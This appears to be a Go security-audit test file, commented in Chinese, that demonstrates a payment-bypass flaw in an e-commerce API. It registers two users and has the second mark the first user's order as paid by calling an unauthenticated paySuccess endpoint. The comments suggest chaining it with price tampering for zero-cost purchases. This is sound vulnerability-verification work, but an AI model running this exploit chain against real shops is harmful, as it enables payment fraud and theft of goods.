package test

// C3: 支付接口绕过 -- 完整攻击链(两个用户, 跨账户支付)
// 运行: go test ./test/ -v -timeout 120s -count=1 -run TestC3
//
// 漏洞根因: service/mall/mall_order.go:111-126 PaySuccess 函数
//   - 函数签名: PaySuccess(orderNo string, payType int)
//   - 无 userId/token 参数, 不校验订单归属
//   - 直接通过 orderNo 查询订单并标记为已支付
//   - 无支付回调验证, 无金额校验
//
// 攻击链闭环:
//   [用户A] 注册 -> 登录 -> 设置地址 -> 添加购物车 -> 下单(获得orderNo)
//   [用户B] 注册 -> 登录 -> 用A的orderNo调用 /api/v1/paySuccess -> A的订单被标记为已支付
//   [验证]   用户B成功支付了用户A的订单, 支付绕过漏洞存在
//
// 影响:
//   - 攻击者可为他人订单"支付", 绕过真实支付流程
//   - 配合C1(价格篡改): 改价格为1分 -> 下单 -> 直接调paySuccess -> 0元购

import (
	"encoding/json"
	"fmt"
	"net/url"
	"strings"
	"testing"
)

// TestC3_PaySuccessNoOwnership 完整攻击链: 用户B支付用户A的订单
func TestC3_PaySuccessNoOwnership(t *testing.T) {
	// ---- 阶段1: 受害者(用户A)正常下单 ----
	t.Log("=== 阶段1: 受害者(用户A)正常下单 ===")
	userA := uniqueName("va")
	tokenA := registerAndLogin(t, userA, "password123")
	addrID := ensureAddress(t, tokenA)

	// 用户A添加购物车
	cartItemID := addCartItem(t, tokenA, 10902, 1)

	// 用户A下单
	t.Log("  用户A下单...")
	orderBody := map[string]interface{}{"cartItemIds": []int{cartItemID}, "addressId": addrID}
	resp := doReq(t, "POST", "/api/v1/saveOrder", orderBody, tokenA)
	r := parseResp(t, resp)
	if r.ResultCode != 200 {
		t.Fatalf("用户A下单失败(%d): %s", r.ResultCode, r.Message)
	}

	// 解析订单号
	var orderNo string
	if err := json.Unmarshal(r.Data, &orderNo); err != nil {
		var orderData map[string]interface{}
		json.Unmarshal(r.Data, &orderData)
		if no, ok := orderData["orderNo"].(string); ok {
			orderNo = no
		} else {
			t.Fatalf("解析订单号失败, data: %s", string(r.Data))
		}
	}
	t.Logf("  用户A的订单号: %s", orderNo)

	// ---- 阶段2: 攻击者(用户B)尝试支付A的订单 ----
	t.Log("=== 阶段2: 攻击者(用户B)尝试支付用户A的订单 ===")
	userB := uniqueName("vb")
	tokenB := registerAndLogin(t, userB, "password456")

	// 攻击! 用户B用A的orderNo调paySuccess
	payURL := fmt.Sprintf("/api/v1/paySuccess?orderNo=%s&payType=1", url.QueryEscape(orderNo))
	t.Logf("  攻击者请求: GET %s", payURL)
	resp = doReq(t, "GET", payURL, nil, tokenB)
	r = parseResp(t, resp)

	// ---- 阶段3: 验证攻击结果 ----
	t.Log("=== 阶段3: 验证攻击结果 ===")
	if r.ResultCode == 200 && strings.Contains(r.Message, "成功") {
		t.Logf("[C3 确认] 攻击者(%s)成功支付了用户(%s)的订单 %s!", userB, userA, orderNo)
		t.Logf("  漏洞: PaySuccess 不校验订单归属, 任何人可调用")
		t.Logf("  源码: service/mall/mall_order.go:111-126")
	} else if r.ResultCode == 200 {
		t.Logf("[C3 确认] 支付接口返回200, 可能已生效. 响应: %s", r.Message)
	} else {
		t.Errorf("[C3 未确认] 攻击者支付返回 %d: %s", r.ResultCode, r.Message)
		t.Logf("  (可能已修复, 或订单状态不允许再次支付)")
	}
}

// TestC3_PaySuccessNoAuth 验证: 无登录态也能调用支付接口
// 闭环: 不带token调用paySuccess -> 检查是否被认证中间件拦截
func TestC3_PaySuccessNoAuth(t *testing.T) {
	payURL := "/api/v1/paySuccess?orderNo=FAKE_ORDER_12345&payType=1"
	resp := doReq(t, "GET", payURL, nil, "")
	r := parseResp(t, resp)

	// 如果接口本身不拦截无认证请求(只是订单号不存在导致失败), 说明认证层缺失
	if r.ResultCode != 200 {
		if strings.Contains(r.Message, "token") || strings.Contains(r.Message, "登录") {
			t.Logf("[C3] 支付接口有认证拦截, 返回: %s", r.Message)
		} else {
			t.Logf("[C3] 支付接口返回 %d: %s (可能是业务层错误而非认证拦截)", r.ResultCode, r.Message)
		}
	}
}
